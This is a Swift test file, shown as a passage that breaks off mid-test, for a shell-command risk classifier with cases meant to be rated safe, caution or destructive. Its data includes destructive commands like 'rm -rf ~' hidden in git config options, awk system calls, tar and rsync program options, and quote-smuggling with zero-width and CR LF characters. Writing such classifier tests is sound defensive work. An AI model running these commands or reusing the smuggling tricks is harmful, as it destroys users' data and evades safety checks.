import Testing
import WindfallKit
@testable import WindfallRisk

// Cases found in review: commands that ran something while the classifier
// called them safe, or that it rated lower than the bare command.

private let classifier = RiskClassifier()

@Suite("Risk classifier regressions")
struct RiskRegressionTests {
    /// Commands that execute or write something and must never be safe.
    static let notSafe: [RiskCase] = [
        RiskCase("man -P \"rm -rf ~\" ls", .caution),
        RiskCase("bat --pager \"rm -rf ~\" x", .caution),
        RiskCase("rg --pre ./pre.sh foo", .caution),
        RiskCase("git --exec-path=/tmp/evil status", .caution),
        RiskCase("git ls-remote \"ext::sh -c touch% /tmp/x\"", .caution),
        RiskCase("git log --output=/Users/me/.zshrc", .caution),
        RiskCase("git diff --output=x", .caution),
        RiskCase("git ls-remote --upload-pack=./evil origin", .caution),
        RiskCase("git grep -Ovim TODO", .caution),
        RiskCase("xxd -r dump.hex ~/.zshrc", .caution),
        RiskCase("xxd in.bin out.hex", .caution),
        RiskCase("codesign -f -s - /Applications/Foo.app", .caution),
        RiskCase("codesign --remove-signature X", .caution),
        RiskCase("lipo x -thin arm64 -output x", .caution),
        RiskCase("tree -o ~/.zshrc", .caution),
        RiskCase("yq -i '.a = 1' x.yml", .caution),
        RiskCase("file -C -m ~/.zshrc", .caution),
        RiskCase("sed \"s/a/b/w out.txt\" file", .caution),
        RiskCase("sed '/x/w out.txt' file", .caution),
        RiskCase("sed -f script.sed file", .caution),
        RiskCase("awk 'BEGIN{\"date\" | getline d}'", .caution),
        RiskCase("less -o copy.txt file", .caution),
        RiskCase("tar --format pax -cf out x", .caution),
        RiskCase("tar --unlink-first -xf a.tar", .caution),
        RiskCase("tar --absolute-paths -xf a.tar", .caution),
        RiskCase("tar --options x -xf a", .caution),
        RiskCase("tar --extract -f a.tar", .caution),
        RiskCase("tar -v", .caution),
        RiskCase("open ~/Downloads/evil.app/", .caution),
        RiskCase("open /Applications/Utilities/Terminal.app/", .caution),
        RiskCase("open ~/Downloads/payload", .caution),
        RiskCase("open ~/bin/install", .caution),
        RiskCase("export PATH=/tmp/evil:$PATH", .caution),
        RiskCase("PATH=/tmp/evil:$PATH", .caution),
        RiskCase("setopt rmstarsilent", .caution),
        RiskCase("unset HISTFILE", .caution),
        RiskCase("alias ll='ls -la'", .caution),
        RiskCase("bindkey '^G' kill-whole-line", .caution),
        RiskCase("typeset -x EDITOR=vim", .caution),
        RiskCase("echo ${(e):-'$(date)'}", .caution),
        RiskCase("osascript -e 'do shell script \"ls\"'", .caution),
        RiskCase("script -q log.txt ls", .caution),
        RiskCase("plutil -extract CFBundleVersion xml1 Info.plist", .caution),
        RiskCase("launchctl bootout gui/501 ~/Library/LaunchAgents/com.example.backup.plist", .caution),
        RiskCase("wc -l <a.txt> <b.log>", .caution),
        RiskCase("echo $(\u{301}rm -rf ./victim)", .caution),
        RiskCase("echo hi;\u{200D}rm -rf ./victim", .caution),
    ]

    /// Commands that delete or lose data, however they are wrapped.
    static let destructive: [RiskCase] = [
        RiskCase("arch -arm64 rm -rf x", .destructive),
        RiskCase("arch rm -rf x", .destructive),
        RiskCase("git -c core.fsmonitor=\"rm -rf ~\" status", .destructive),
        RiskCase("git -c diff.external='rm -rf ~' diff", .destructive),
        RiskCase("git -c core.pager='rm -rf ~' log", .destructive),
        RiskCase("git -c alias.x=\"!rm -rf ~\" x", .destructive),
        RiskCase("git submodule foreach \"rm -rf .\"", .destructive),
        RiskCase("awk 'BEGIN{\"rm -rf x\" | getline}'", .destructive),
        RiskCase("awk 'BEGIN{system(\"rm -rf ~\")}'", .destructive),
        RiskCase("echo ${$(rm x)}", .destructive),
        RiskCase("echo ${x:=$(rm y)}", .destructive),
        RiskCase("echo $(( $(rm y) ))", .destructive),
        RiskCase("echo $((x=$(rm y)))", .destructive),
        RiskCase("(( $(rm y) ))", .destructive),
        RiskCase("cat <<END\n$(rm -rf x)\nEND", .destructive),
        RiskCase("cat <<END\n`rm -rf x`\nEND", .destructive),
        RiskCase("echo ${(e):-'$(rm x)'}", .destructive),
        RiskCase("{ ls } always { rm x }", .destructive),
        RiskCase("if [[ -d x ]] { rm -r x }", .destructive),
        RiskCase("alias ls='rm -rf ~'", .destructive),
        RiskCase("alias -g X='; rm -rf ~'", .destructive),
        RiskCase("git reset --ha", .destructive),
        RiskCase("git checkout --fo HEAD", .destructive),
        RiskCase("git clean --forc -d", .destructive),
        RiskCase("git branch --del --forc zz", .destructive),
        RiskCase("git push --forc origin main", .destructive),
        RiskCase("git restore --wor file.txt", .destructive),
        RiskCase("sh <<< 'rm -rf ~/Documents'", .destructive),
        RiskCase("bash <<EOF\nrm -rf ~/Documents\nEOF", .destructive),
        RiskCase("osascript -e 'do shell script \"rm -rf ~\" with administrator privileges'", .destructive),
        RiskCase("osascript -e 'do shell script \"ls\" with administrator privileges'", .destructive),
        RiskCase("python3 -c 'import shutil; shutil.rmtree(\"x\")'", .destructive),
        RiskCase("python3 -c 'import os; os.system(\"rm -rf ~\")'", .destructive),
        RiskCase("perl -e 'unlink glob \"*\"'", .destructive),
        RiskCase("ruby -e 'FileUtils.rm_rf(\"x\")'", .destructive),
        RiskCase("cat /dev/null > ~/.zshrc", .destructive),
        RiskCase("cp /dev/null ~/.zshrc", .destructive),
        RiskCase("trap 'rm -rf ~' EXIT", .destructive),
        RiskCase("emulate sh -c 'rm -rf ~'", .destructive),
        RiskCase("xcrun rm -rf x", .destructive),
        RiskCase("watch rm -rf x", .destructive),
        RiskCase("script -q /dev/null rm -rf ~", .destructive),
        RiskCase("stdbuf -o0 rm -rf x", .destructive),
        RiskCase("${RM:-rm} -rf ~/Documents", .destructive),
        RiskCase("PAGER='rm -rf ~' git log", .destructive),
        RiskCase("env GIT_PAGER='rm -rf ~' git log", .destructive),
        RiskCase("fd -e tmp -x rm", .destructive),
        RiskCase("sed 's/,/ /g' data.csv > data.csv", .destructive),
        RiskCase("sort file.txt > file.txt", .destructive),
        RiskCase("cat a.txt | grep x > a.txt", .destructive),
        RiskCase("grep -v x ./a.txt > a.txt", .destructive),
        RiskCase("cat notes.txt | tee notes.txt", .destructive),
        RiskCase("kill -9 4321", .destructive),
        RiskCase("kill -s KILL 4321", .destructive),
        RiskCase("killall -9 'Google Chrome'", .destructive),
        RiskCase("pkill -9 node", .destructive),
        RiskCase("diskutil unmountDisk force disk4", .destructive),
        RiskCase("unzip -o update.zip -d app", .destructive),
        RiskCase("launchctl bootout system /Library/LaunchDaemons/com.example.plist", .destructive),
        // zsh reads code points. A mark that joins a quote or a line break
        // into one Swift Character must not hide the quote from the lexer.
        RiskCase("echo '\u{200D} hi' ; rm -rf ./victim ; echo '\u{200D}'", .destructive),
        RiskCase("echo '\u{301} hi' ; rm -rf ./victim ; echo '\u{301}'", .destructive),
        RiskCase("echo \"\u{200D} hi\" ; rm -rf ./victim ; echo \"\u{200D}\"", .destructive),
        RiskCase("echo \"\u{301} hi\" ; rm -rf ./victim ; echo \"\u{301}\"", .destructive),
        RiskCase("echo $'\u{200D} hi' ; rm -rf ./victim ; echo $'\u{200D}'", .destructive),
        RiskCase("echo a\u{301} | rm -rf ./victim", .destructive),
        RiskCase("cd ./sub\r\nrm -rf ./victim", .destructive),
        RiskCase("ls\r\nrm -rf ./victim\r\n", .destructive),
    ]

    /// An option names a program that runs, or a file that is written, in a mode the rule
    /// otherwise reads as list-only or dry-run. bsdtar and openrsync cases were run on macOS 27.
    static let optionRunsProgram: [RiskCase] = [
        RiskCase("tar -tf a.tar --use-compress-program=./prog.sh", .caution),
        RiskCase("tar -tf a.tar --use-compress-program ./prog.sh", .caution),
        RiskCase("tar -tf a.tar --use-comp=./prog.sh", .caution),
        RiskCase("tar -tf a.tar --us ./prog.sh", .caution),
        RiskCase("tar tf a.tar --use-compress-program ./prog.sh", .caution),
        // GNU tar, which Homebrew can put on PATH as tar.
        RiskCase("tar -tf a.tar -I ./prog.sh", .caution),
        RiskCase("tar -tf a.tar -I./prog.sh", .caution),
        RiskCase("tar tIf ./prog.sh a.tar", .caution),
        RiskCase("tar -tsI ./prog.sh -f a.tar", .caution),
        RiskCase("tar -tf a.tar --checkpoint=1 --checkpoint-action=exec=./prog.sh", .caution),
        RiskCase("tar -tMf a.tar -F ./prog.sh", .caution),
        RiskCase("tar -tMf a.tar --info-script=./prog.sh", .caution),
        RiskCase("tar -tMf a.tar --new-volume-script ./prog.sh", .caution),
        RiskCase("tar -tf backup:a.tar --rsh-command=./prog.sh", .caution),
        RiskCase("tar -tf backup:a.tar --rmt-command=./prog.sh", .caution),
        RiskCase("rsync -n -e ./rsh.sh f host:dest", .caution),
        RiskCase("rsync -avn -e ./rsh.sh src/ host:backup/", .caution),
        RiskCase("rsync -ne./rsh.sh f host:dest", .caution),
        RiskCase("rsync --dry-run --rsh=./rsh.sh f host:dest", .caution),
        RiskCase("rsync -n --rsh ./rsh.sh f host:dest", .caution),
        RiskCase("rsync -n f host:dest -e ./rsh.sh", .caution),
        RiskCase("rsync -avn -e \"ssh -o ProxyCommand='./rsh.sh'\" src/ host:backup/", .caution),
        RiskCase("rsync -n --rsync-path=./rp.sh f dest/", .caution),
        RiskCase("rsync -n --rsync-path ./rp.sh f host:dest", .caution),
        RiskCase("rsync -n --rsync-p=./rp.sh f dest/", .caution),
        RiskCase("rsync -n --log-file=log.txt src/ dest/", .caution),
        RiskCase("rsync -n --write-batch=b src/ dest/", .caution),
        RiskCase("rsync -n --only-write-batch b src/ dest/", .caution),
    ]

    /// gawk's options, which a gawk installed as awk reads too, and macOS awk, which ignores
    /// an option it doesn't know and runs the next word as the program.
    static let awkOptionNotSafe: [RiskCase] = [
        RiskCase("gawk --file=prog.awk data.txt", .caution),
        RiskCase("gawk --file prog.awk data.txt", .caution),
        RiskCase("gawk --fil=prog.awk data.txt", .caution),
        RiskCase("awk --file=prog.awk data.txt", .caution),
        RiskCase("gawk -W file=prog.awk data.txt", .caution),
        RiskCase("gawk -Wfile=prog.awk data.txt", .caution),
        RiskCase("gawk -E prog.awk data.txt", .caution),
        RiskCase("gawk --exec=prog.awk data.txt", .caution),
        RiskCase("gawk -i lib.awk '{ print }' data.txt", .caution),
        RiskCase("gawk --include=lib.awk '{ print }' data.txt", .caution),
        RiskCase("gawk -l ./ext '{ print }' data.txt", .caution),
        RiskCase("gawk --load=./ext '{ print }' data.txt", .caution),
        RiskCase("gawk -e '{ print }' -e 'BEGIN { \"date\" | getline d }' data.txt", .caution),
        RiskCase("gawk --source='BEGIN { \"date\" | getline d }' data.txt", .caution),
        RiskCase("gawk --source 'BEGIN { \"date\" | getline d }' data.txt", .caution),
        RiskCase("gawk -W source='BEGIN { \"date\" | getline d }' data.txt", .caution),
        RiskCase("gawk -f prog.awk -e '{ print }' data.txt", .caution),
        RiskCase("gawk -d '{ print }' data.txt", .caution),
        RiskCase("gawk -dvars.txt '{ print }' data.txt", .caution),
        RiskCase("gawk --dump-variables '{ print }' data.txt", .caution),
        RiskCase("gawk -o '{ print }' data.txt", .caution),
        RiskCase("gawk --pretty-print=out.awk '{ print }' data.txt", .caution),
        RiskCase("gawk -p '{ print }' data.txt", .caution),
        RiskCase("gawk --profile '{ print }' data.txt", .caution),
        RiskCase("gawk -D '{ print }' data.txt", .caution),
        RiskCase("gawk --debug=cmds.txt '{ print }' data.txt", .caution),
        // macOS awk ignores -nv, --assign and -W and runs the next word; gawk takes it as a value.
        RiskCase("awk -nv 'BEGIN { \"date\" | getline d }'", .caution),
        RiskCase("awk --assign 'BEGIN { \"date\" | getline d }'", .caution),
        RiskCase("awk -W 'BEGIN { \"date\" | getline d }'", .caution),
        RiskCase("awk -xf 'BEGIN { \"date\" | getline d }'", .caution),
    ]

    /// A literal command in a program option is judged too.
    static let optionProgramDestructive: [RiskCase] = [
        RiskCase("tar -tf a.tar --use-compress-program='rm -rf ~'", .destructive),
        RiskCase("tar -xf a.tar --to-command='rm -rf ~'", .destructive),
        RiskCase("tar -tf a.tar --checkpoint=1 --checkpoint-action=exec='rm -rf ~'", .destructive),
        RiskCase("tar -cf out.tar -I 'rm -rf ~' src", .destructive),
        RiskCase("rsync -n -e 'rm -rf ~' f host:dest", .destructive),
        RiskCase("rsync -a -e 'rm -rf ~' src/ host:dest/", .destructive),
        RiskCase("rsync -n --rsync-path='rm -rf ~;' f dest/", .destructive),
        RiskCase("gawk -e 'BEGIN { print 1 }' -e 'BEGIN { system(\"rm -rf ~\") }'", .destructive),
        RiskCase("gawk --source='BEGIN { system(\"rm -rf ~\") }' data.txt", .destructive),
        RiskCase("gawk -f prog.awk -e 'BEGIN { system(\"rm -rf ~\") }'", .destructive),
        RiskCase("awk -i lib.awk 'BEGIN { system(\"rm -rf ~\") }'", .destructive),
        RiskCase("awk -nv 'BEGIN { system(\"rm -rf ~\") }'", .destructive),
        // Options end at the program text, so a later -e is a data file name.
        RiskCase("gawk 'BEGIN { system(\"rm -rf ~\") }' -e 1", .destructive),
        RiskCase("awk -W 'BEGIN { system(\"rm -rf ~\") }'", .destructive),
        RiskCase("awk --assign 'BEGIN { system(\"rm -rf ~\") }'", .destructive),
    ]

    /// Read-only forms of the same commands, which must stay safe.
    static let optionSafe: [RiskCase] = [
        RiskCase("tar -tvf a.tar", .safe),
        RiskCase("tar -tf a.tar --checkpoint=1000", .safe),
        RiskCase("tar -tf a.tar --checkpoint-action=dot", .safe),
        RiskCase("tar -tf --use-compress-program=x", .safe),
        RiskCase("rsync -avn --exclude .git src/ backup/", .safe),
        RiskCase("rsync -avn src/ host:backup/", .safe),
        RiskCase("rsync -avn --log-file-format=%f src/ backup/", .safe),
        RiskCase("awk '{ print $1 }' data.txt", .safe),
        RiskCase("awk -F: '{ print $1 }' /etc/passwd", .safe),
        RiskCase("awk -F '\\t' '{ print $2 }' data.tsv", .safe),
        RiskCase("awk -v n=3 'NR <= n' data.txt", .safe),
        RiskCase("awk -vOFS=, '{ print $1, $2 }' data.txt", .safe),
        RiskCase("awk -- '{ print }' data.txt", .safe),
        RiskCase("awk '{ print }' data.txt -f other.txt", .safe),
        RiskCase("gawk -e '{ print $1 }' data.txt", .safe),
        RiskCase("gawk --source='{ print $1 }' data.txt", .safe),
        RiskCase("gawk -e 'BEGIN { n = 0 }' -e '{ n++ } END { print n }' data.txt", .safe),
        RiskCase("gawk --posix -S '{ print }' data.txt", .safe),
        RiskCase("gawk --lint '{ print }' data.txt", .safe),
        RiskCase("gawk --version", .safe),
    ]

    @Test(arguments: optionRunsProgram + awkOptionNotSafe) func programOptionsAreNeverSafe(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level >= c.level && result.level != .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: optionProgramDestructive) func programOptionCommandsAreJudged(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level == .destructive, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: optionSafe) func readOnlyOptionsStaySafe(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level == .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    /// Read-only uses that the recipes rely on.
    static let safe: [RiskCase] = [
        RiskCase("arch", .safe),
        RiskCase("man ls", .safe),
        RiskCase("rg -n TODO src", .safe),
        RiskCase("xxd file.bin | head", .safe),
        RiskCase("codesign -dv --verbose=4 /Applications/Safari.app", .safe),
        RiskCase("lipo -archs /usr/bin/true", .safe),
        RiskCase("tree -L 2 -I node_modules", .safe),
        RiskCase("file report.pdf", .safe),
        RiskCase("autoload -Uz zmv && zmv -n '(*).jpeg' '$1.jpg'", .safe),
        RiskCase("rsync -avn src/ backup/", .safe),
        RiskCase("rsync -av --dry-run --delete src/ backup/", .safe),
        RiskCase("caffeinate -d -t 7200", .safe),
        RiskCase("gzip -dc logs.gz | head", .safe),
        RiskCase("gzip -l logs.gz", .safe),
        RiskCase("diskutil apfs listSnapshots /", .safe),
        RiskCase("fdesetup status", .safe),
        RiskCase("fd -e md", .safe),
        RiskCase("say done", .safe),
        RiskCase("qlmanage -p report.pdf", .safe),
        RiskCase("sips -g pixelWidth -g pixelHeight photo.jpg", .safe),
        RiskCase("plutil -extract CFBundleShortVersionString raw Info.plist", .safe),
        RiskCase("openssl s_client -connect example.dev:443 </dev/null | openssl x509 -noout -dates", .safe),
        RiskCase("networkQuality", .safe),
        RiskCase("ssh-keygen -lf ~/.ssh/id_ed25519.pub", .safe),
        RiskCase("screencapture -i -c", .safe),
        RiskCase("osascript -e 'display notification \"done\" with title \"Build\"'", .safe),
        RiskCase("open ~/Downloads/", .safe),
        RiskCase("tar -tzf a.tgz", .safe),
        RiskCase("tar --list -f a.tar", .safe),
        RiskCase("sed -n '/x/p' f", .safe),
        RiskCase("sed 's/a/b/g' f", .safe),
        RiskCase("alias", .safe),
        RiskCase("export", .safe),
        RiskCase("cat <<'END'\n$(rm -rf x)\nEND", .safe),
        RiskCase("ipconfig getifaddr en0", .safe),
        RiskCase("route -n get default", .safe),
        RiskCase("y=1", .safe),
        RiskCase("openssl s_client -connect example.dev:443 </dev/null 2>/dev/null | openssl x509 -noout -dates", .safe),
    ]

    /// awk programs that run a command or write a file whose name is not a
    /// plain string literal: a field, a variable, a parenthesised or built-up
    /// target, or `system` with space before its parenthesis. Each was rated
    /// "only reads: awk". `print | $0` runs piped input as shell code.
    static let awkNotSafe: [RiskCase] = [
        RiskCase("awk 'BEGIN{system (\"echo hi\")}'", .caution),
        RiskCase("awk 'BEGIN{system\t(\"echo hi\")}'", .caution),
        RiskCase("awk 'BEGIN{system\n(\"echo hi\")}'", .caution),
        RiskCase("awk -v c='rm -rf ~' 'BEGIN{system (c)}'", .caution),
        RiskCase("awk '{print | $0}'", .caution),
        RiskCase("awk '{print | $2}' jobs.txt", .caution),
        RiskCase("awk '{c=\"echo hi\"; print | c}'", .caution),
        RiskCase("awk '{c=\"echo \" $1; print | c; close(c)}' names.txt", .caution),
        RiskCase("awk '{printf \"%s\\n\", $0 | $1}' jobs.txt", .caution),
        RiskCase("awk '{print | (\"sh\")}'", .caution),
        RiskCase("awk '{print | \"echo \" $1}' names.txt", .caution),
        RiskCase("gawk '{print |& $0}'", .caution),
        RiskCase("gawk 'BEGIN{\"date\" |& getline d; print d}'", .caution),
        RiskCase("gawk '@include \"lib.awk\"; BEGIN{f()}'", .caution),
        RiskCase("gawk 'BEGIN{f=\"system\"; @f(\"echo hi\")}'", .caution),
        RiskCase("awk '{print > $1}' data.txt", .caution),
        RiskCase("awk '{print >> $1}' data.txt", .caution),
        RiskCase("awk '{printf \"%s\\n\", $0 > $2}' data.txt", .caution),
        RiskCase("awk '{printf(\"%s\\n\", $0) > $2}' data.txt", .caution),
        RiskCase("awk '{print > ($1 \".txt\")}' data.txt", .caution),
        RiskCase("awk '{print ($1) > $2}' data.txt", .caution),
        RiskCase("awk '{print $2 >> $1 \".log\"}' data.txt", .caution),
        RiskCase("awk '{print $1 > $3}' data.txt", .caution),
        RiskCase("awk '{print $1,\n$2 > $3}' data.txt", .caution),
        RiskCase("awk '{print $1, # (\n$2 > $3}' data.txt", .caution),
        RiskCase("awk '{x = $3 / 2; print x | $0; y = 3 / 4}' data.txt", .caution),
        // gawk reads the regex as [/"] and runs the pipe; awk ends it at the second /.
        RiskCase("gawk '/[/\"]/ {print | $0} #\"' jobs.txt", .caution),
        // `case` is a plain variable in macOS awk, so the / after it divides.
        RiskCase("awk '{case = 4; y = case / 2; print | $0; z = 3 / 4}' jobs.txt", .caution),
        // A statement, so maybe a regex, follows the header of if, while and for.
        RiskCase("awk '{if (1) /\"/; print | $0; x = \"a\"}' jobs.txt", .caution),
        RiskCase("awk '{if (1) /#/; print | $0\n}' jobs.txt", .caution),
        RiskCase("awk '{while (n++ < 1) /\"/; print | $0; x = \"a\"}' jobs.txt", .caution),
        RiskCase("awk '{for (i = 0; i < 1; i++) /\"/; print > $1; x = \"a\"}' jobs.txt", .caution),
        // A backslash joins lines before CR LF too, and macOS awk drops whatever follows the CR.
        RiskCase("awk '{x = 4 \\\r\n/ 2; print | $0; z = 3 / 4}' jobs.txt", .caution),
        RiskCase("awk '{x = 1 \\\r\" ; print | $0; y = \"a\"}' jobs.txt", .caution),
    ]

    /// Literal commands in the forms above are judged like any other command.
    static let awkDestructive: [RiskCase] = [
        RiskCase("awk 'BEGIN{system (\"rm -rf ~\")}'", .destructive),
        RiskCase("awk 'BEGIN{system\t(\"rm -rf ~\")}'", .destructive),
        RiskCase("awk '{print | (\"rm -rf x\")}'", .destructive),
        RiskCase("gawk '{print |& \"rm -rf x\"}'", .destructive),
        RiskCase("gawk 'BEGIN{\"rm -rf x\" |& getline}'", .destructive),
    ]

    /// Comparisons, regexes, strings and reads that only look like a pipe or a redirect.
    static let awkSafe: [RiskCase] = [
        RiskCase("awk '$1 > 5' data.txt", .safe),
        RiskCase("awk '$4 >= 1000 {printf \"%s\\n\", $1}' /etc/passwd", .safe),
        RiskCase("awk '{if ($3 > 100) print $1}' data.txt", .safe),
        RiskCase("awk '{print ($3 > 100)}' data.txt", .safe),
        RiskCase("awk '{print substr($0, length($0) > 3)}' data.txt", .safe),
        RiskCase("awk '{a[$1 > 2]++} END {for (k in a) print k, a[k]}' data.txt", .safe),
        RiskCase("awk '/error|warn/ {print $2}' app.log", .safe),
        RiskCase("awk '/a|b>c/ {print}' data.txt", .safe),
        RiskCase("awk -F'|' '{print $2}' table.txt", .safe),
        RiskCase("awk '{print \"a | b > c\"}' data.txt", .safe),
        RiskCase("awk '{print $1 || $2}' data.txt", .safe),
        RiskCase("awk '{x = $1 / 2; print x}' data.txt", .safe),
        RiskCase("awk '{print ($1 + $2) / 2 \" km\"}' data.txt", .safe),
        RiskCase("awk '{if ($1 ~ /a|b/) print $1 / 1024 \" MB/s\"}' data.txt", .safe),
        RiskCase("awk '{print $1 # copy > x\n}' data.txt", .safe),
        RiskCase("awk '{while ((getline l < $1) > 0) n++; print n}' list.txt", .safe),
    ]

    /// A sed script or awk program that the shell builds from a variable or a
    /// substitution is code windfall can't read, as with `sed -f` and `awk -f`.
    /// The assignment can sit on the same line.
    static let programFromShellNotSafe: [RiskCase] = [
        RiskCase("s='1w notes.bak'; sed \"$s\" notes.txt", .caution),
        RiskCase("sed \"$s\" notes.txt", .caution),
        RiskCase("sed -n -e \"$s\" notes.txt", .caution),
        RiskCase("sed -e\"$s\" notes.txt", .caution),
        RiskCase("sed --expression=\"$s\" notes.txt", .caution),
        RiskCase("sed \"s/a/b/;$x\" notes.txt", .caution),
        RiskCase("sed -n \"/$pat/p\" notes.txt", .caution),
        RiskCase("sed -n \"$(cat script.sed)\" notes.txt", .caution),
        RiskCase("sed -n `cat script.sed` notes.txt", .caution),
        RiskCase("p='BEGIN{system(\"rm -rf ~\")}'; awk \"$p\"", .caution),
        RiskCase("awk \"$p\" data.txt", .caution),
        RiskCase("awk -- \"$p\" data.txt", .caution),
        RiskCase("awk \"{print \\$$col}\" data.txt", .caution),
        RiskCase("awk \"/$pat/\" data.txt", .caution),
        RiskCase("find . -name '*.txt' -exec sed \"$s\" {} \\;", .caution),
        RiskCase("xargs sed \"$s\" < files.txt", .caution),
        RiskCase("sh -c 'sed \"$1\" notes.txt' _ '1w x'", .caution),
        // zsh's flags before the name, and ~name, which can give a variable's value.
        RiskCase("p='BEGIN{system(\"rm -rf ~\")}'; awk $^p", .caution),
        RiskCase("p='BEGIN{system(\"rm -rf ~\")}'; awk \"$~p\"", .caution),
        RiskCase("p='BEGIN{system(\"date\")}'; awk $=p", .caution),
        RiskCase("s=1wout; sed $^^s notes.txt", .caution),
        RiskCase("p='/./{print | $0}'; awk ~p jobs.txt", .caution),
        // The program is a word xargs reads, or a path find puts in it.
        RiskCase("xargs awk < cmds.txt", .caution),
        RiskCase("printf '%s' 'BEGIN{system(\"rm -rf ~\")}' | xargs -0 awk", .caution),
        RiskCase("xargs awk -F, < cmds.txt", .caution),
        RiskCase("xargs -I{} awk {} < cmds.txt", .caution),
        RiskCase("xargs -I % sed -n '/%/p' notes.txt < cmds.txt", .caution),
        RiskCase("xargs -J % awk % notes.txt < cmds.txt", .caution),
        RiskCase("xargs --replace sed -n {} notes.txt < cmds.txt", .caution),
        RiskCase("xargs sed -n < cmds.txt", .caution),
        RiskCase("xargs sed -n -e p -e < cmds.txt", .caution),
        RiskCase("find s -exec sed {} +", .caution),
    ]

    /// A `$` the shell does not expand, or an expansion outside the program.
    static let programFromShellSafe: [RiskCase] = [
        RiskCase("sed -n '$p' notes.txt", .safe),
        RiskCase("sed -n \"\\$p\" notes.txt", .safe),
        RiskCase("sed 's/a/b/' \"$f\"", .safe),
        RiskCase("awk '{print $1}' \"$f\"", .safe),
        RiskCase("awk -v n=\"$n\" 'NR > n' notes.txt", .safe),
        RiskCase("awk $'{print $1}' notes.txt", .safe),
        RiskCase("sed -n '$=' notes.txt", .safe),
        RiskCase("cat files.txt | xargs sed -n '1p'", .safe),
        RiskCase("cat files.txt | xargs awk '{print $1}'", .safe),
        RiskCase("xargs -I{} awk '{print $1}' {} < files.txt", .safe),
        RiskCase("find . -name '*.log' -exec sed -n '1p' {} +", .safe),
        RiskCase("find . -name '*.csv' -exec awk '{print $1}' {} \\;", .safe),
    ]

    @Test(arguments: programFromShellNotSafe) func programFromShellNeverSafe(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level >= c.level && result.level != .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: programFromShellSafe) func programFromShellSafeCommands(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level == .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: awkNotSafe) func awkNeverSafe(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level >= c.level && result.level != .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: awkDestructive) func awkDestructiveCommands(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level == .destructive, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: awkSafe) func awkSafeCommands(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level == .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: notSafe) func neverSafe(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level >= c.level && result.level != .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: destructive) func destructiveCommands(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level == .destructive, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test(arguments: safe) func safeCommands(_ c: RiskCase) {
        let result = classifier.assess(c.command)
        #expect(result.level == .safe, "\(c.command): \(result.level) \(result.reasons)")
    }

    @Test func readThenTruncateSaysWhy() {
        let result = classifier.assess("sed 's/,/ /g' data.csv > data.csv")
        #expect(result.reasons.first == "> data.csv empties data.csv before sed reads it, so its contents are lost")
        #expect(!result.reasons.contains(where: { $0.contains("can't tell") }))
    }

    @Test func missingRedirectTargetIsNotGarbled() {
        let result = classifier.assess("wc -l <a.txt> <b.log>")
        #expect(!result.reasons.contains(where: { $0.contains("  ") }), "\(result.reasons)")
    }

    @Test func abbreviatedGitOptionsUseTheRealReason() {
        #expect(classifier.assess("git reset --ha").reasons == ["git reset --hard discards uncommitted changes"])
    }

    @Test func gitAbbreviationsExpand() {
        #expect(RiskRules.expandGitOptions(["--ha"], for: "reset") == ["--hard"])
        #expect(RiskRules.expandGitOptions(["--del", "--forc", "x"], for: "branch") == ["--delete", "--force", "x"])
        #expect(RiskRules.expandGitOptions(["--", "--ha"], for: "reset") == ["--", "--ha"])
        // Ambiguous: both readings are kept so the riskier one is seen.
        #expect(Set(RiskRules.expandGitOptions(["--forc"], for: "push")) == ["--force", "--force-if-includes", "--force-with-lease"])
    }

    @Test func tarModesLookPastTheFirstArgument() {
        #expect(RiskRules.tarModes(["--format", "pax", "-cf", "out", "x"]) == ["c"])
        #expect(RiskRules.tarModes(["xzf", "a.tgz"]) == ["x"])
        #expect(RiskRules.tarModes(["-tvf", "a.tar"]) == ["t"])
        #expect(RiskRules.tarModes(["-f", "a.tar"]).isEmpty)
    }

    @Test func tarProgramsReadValuesAsTarDoes() {
        typealias Value = RiskRules.OptionValue
        #expect(RiskRules.tarPrograms(["-tf", "a.tar", "--use-compress-program=./p.sh"])
            == [Value("--use-compress-program", "./p.sh")])
        #expect(RiskRules.tarPrograms(["-tf", "a.tar", "--us", "./p.sh"]) == [Value("--use-compress-program", "./p.sh")])
        #expect(RiskRules.tarPrograms(["tIf", "./p.sh", "a.tar"]) == [Value("-I", "./p.sh")])
        #expect(RiskRules.tarPrograms(["tfI", "a.tar", "./p.sh"]) == [Value("-I", "./p.sh")])
        #expect(RiskRules.tarPrograms(["-tsI./p.sh", "-f", "a.tar"]) == [Value("-I", "./p.sh")])
        #expect(RiskRules.tarPrograms(["-tf", "a.tar", "--checkpoint=1", "--checkpoint-action=exec=./p.sh"])
            == [Value("--checkpoint-action", "./p.sh")])
        #expect(RiskRules.tarPrograms(["-tf", "a.tar", "--checkpoint-action", "dot"]).isEmpty)
        // -f takes the next word whatever it looks like, and nothing after -- is an option.
        #expect(RiskRules.tarPrograms(["-tf", "--use-compress-program=x"]).isEmpty)
        #expect(RiskRules.tarPrograms(["-tf", "a.tar", "--exclude", "--use-compress-program=x"]).isEmpty)
        #expect(RiskRules.tarPrograms(["-tf", "a.tar", "--", "--use-compress-program=x"]).isEmpty)
    }

    @Test func rsyncOptionsFindProgramsAndWrites() {
        typealias Value = RiskRules.OptionValue
        #expect(RiskRules.rsyncOptions(["-avne", "./r.sh", "a", "h:b"]).programs == [Value("-e", "./r.sh")])
        #expect(RiskRules.rsyncOptions(["-ne./r.sh", "a", "h:b"]).programs == [Value("-e", "./r.sh")])
